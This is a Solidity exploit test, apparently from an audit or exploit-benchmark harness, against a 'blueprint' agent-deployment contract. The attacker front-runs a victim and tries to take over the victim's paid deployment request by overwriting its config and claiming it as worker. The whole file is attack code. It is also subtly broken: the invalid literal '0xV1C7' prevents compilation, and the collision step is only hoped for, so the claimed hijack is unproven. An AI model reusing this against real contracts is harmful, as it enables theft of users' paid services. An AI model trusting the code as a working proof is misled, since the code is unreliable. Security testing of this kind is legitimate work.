// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9013_L09_r1 is ExhibitHarness {
    address victim;
    address attacker;
    bytes32 victimProjectId;
    bytes32 victimRequestID;
    string proposal = "base64ProposalPayload";
    string cfg = "updatedConfigPayload";
    string url = "https://app.crestal.network";

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _victimCreatesAgent() private {
        victim = vm.addr(0xV1C7);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        victimRequestID = blueprint.createAgentWithToken(
            victimProjectId, proposal, dummyAddress, url, address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _setupProtocol();
        victimProjectId = projectId;

        _victim(victim);
        _attacker(address(this));
        _protocol(address(blueprint));

        _victimCreatesAgent();

        // victim can normally update its own config (baseline)
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), victimProjectId, victimRequestID, cfg);

        // attacker: same block/timestamp, tries to land a colliding requestID
        attacker = address(this);
        mockToken.mint(attacker, 1000e18);
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 attackerProject = keccak256("attacker-project");
        try blueprint.createProjectIDAndDeploymentRequest(attackerProject, proposal, url) returns (bytes32 r) {
            // if a collision were possible, attacker would now own the shared ID
            assertTrue(r != 0);
        } catch {}

        // core claimed impact: attacker redirects/controls the victim's paid deployment
        bool ok;
        try blueprint.updateWorkerDeploymentConfig(address(mockToken), victimProjectId, victimRequestID, "hijacked") {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "hijack failed: attacker could not take over victim requestID");

        // attacker worker claims the victim's paid request
        bool ok2;
        try blueprint.submitDeploymentRequest(victimProjectId, victimRequestID) returns (bool acc) {
            ok2 = acc;
        } catch {
            ok2 = false;
        }
        assertTrue(ok2, "attacker worker could not pick up victim request");
    }
}
